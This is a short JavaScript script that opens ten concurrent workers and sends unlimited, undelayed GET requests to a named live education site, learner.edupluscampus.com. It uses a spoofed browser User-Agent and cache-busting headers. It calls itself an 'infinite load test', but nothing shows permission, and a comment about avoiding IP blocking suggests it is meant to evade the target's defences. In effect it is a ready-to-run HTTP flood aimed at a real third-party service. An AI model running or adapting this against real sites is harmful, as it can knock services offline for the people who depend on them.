const TARGET_URL = 'https://learner.edupluscampus.com/';
const CONCURRENCY = 10; // Number of simultaneous "worker" streams
const DELAY_MS = 0;    // Wait time between requests (0 for max speed)

let totalRequests = 0;

async function runWorker(workerId) {
    console.log(`Worker ${workerId} started...`);

    while (true) {
        // const start = Date.now();
        try {
            const response = await fetch(TARGET_URL, {
                method: 'GET',
                headers: {
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                    'Cache-Control': 'no-cache'
                }
            });

            totalRequests++;
            // const duration = Date.now() - start;

            console.log(`[Worker ${workerId}] Request #${totalRequests} | Status: ${response.status} `);
            // | ${duration}ms`);

        } catch (err) {
            console.error(`[Worker ${workerId}] Connection Error: ${err.message}`);
        }

        // Optional delay to prevent instant IP blocking
        if (DELAY_MS > 0) {
            await new Promise(resolve => setTimeout(resolve, DELAY_MS));
        }
    }
}

// Initialize the worker pool
console.log(`🔥 Starting INFINITE load test on: ${TARGET_URL}`);
console.log(`Press CTRL+C to stop the test.\n`);

for (let i = 0; i < CONCURRENCY; i++) {
    runWorker(i);
}